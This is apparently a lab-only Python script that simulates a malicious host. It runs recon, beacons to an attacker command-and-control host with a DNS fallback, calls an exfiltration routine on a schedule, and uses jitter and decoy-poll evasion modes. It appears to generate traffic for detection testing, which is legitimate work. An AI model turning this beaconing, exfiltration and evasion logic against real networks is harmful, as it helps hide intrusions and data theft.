"""Pure malicious host (lab-only). RECON -> BEACON -> DNS_FALLBACK (on 403) -> EXFIL.
Evasion mode (EVASION env: none|jitter|decoy|slow) varies the beacon cadence and,
for 'decoy', interleaves benign-looking polls to the target between beacons."""
import os
import socket

from common import net
from roles import behaviors

C2_NAME = os.environ.get("C2_HOST", "attacker_c2")
TARGET_NAME = os.environ.get("TARGET_HOST", "target_env")
CYCLES = int(os.environ.get("CYCLES", "40"))
EVASION = os.environ.get("EVASION", "none")


def _resolve(name: str, fallback: str) -> str:
    try:
        return socket.gethostbyname(name)
    except OSError:
        return fallback


C2_IP = _resolve(C2_NAME, os.environ.get("C2_DNS", "172.30.0.20"))
TARGET_IP = _resolve(TARGET_NAME, "172.30.0.10")
SELF_IP = os.environ.get("SELF_IP", "172.30.0.30")


def main() -> None:
    rng = net.seed_from_env()
    behaviors.recon(TARGET_NAME, TARGET_IP, SELF_IP)
    for c in range(CYCLES):
        blocked = behaviors.beacon(C2_NAME, C2_IP, SELF_IP)
        if blocked:
            behaviors.dns_fallback(C2_IP, SELF_IP, rng)
        if EVASION == "decoy":
            for _ in range(rng.randint(3, 6)):   # bury the beacon among benign polls
                behaviors.benign_poll(TARGET_NAME, rng)
        if c % 10 == 9:
            behaviors.exfil(C2_NAME, C2_IP, SELF_IP, rng)
        base, jit = behaviors.beacon_interval(EVASION, rng)
        net.jittered_sleep(base_s=base, jitter_frac=jit)


if __name__ == "__main__":
    main()
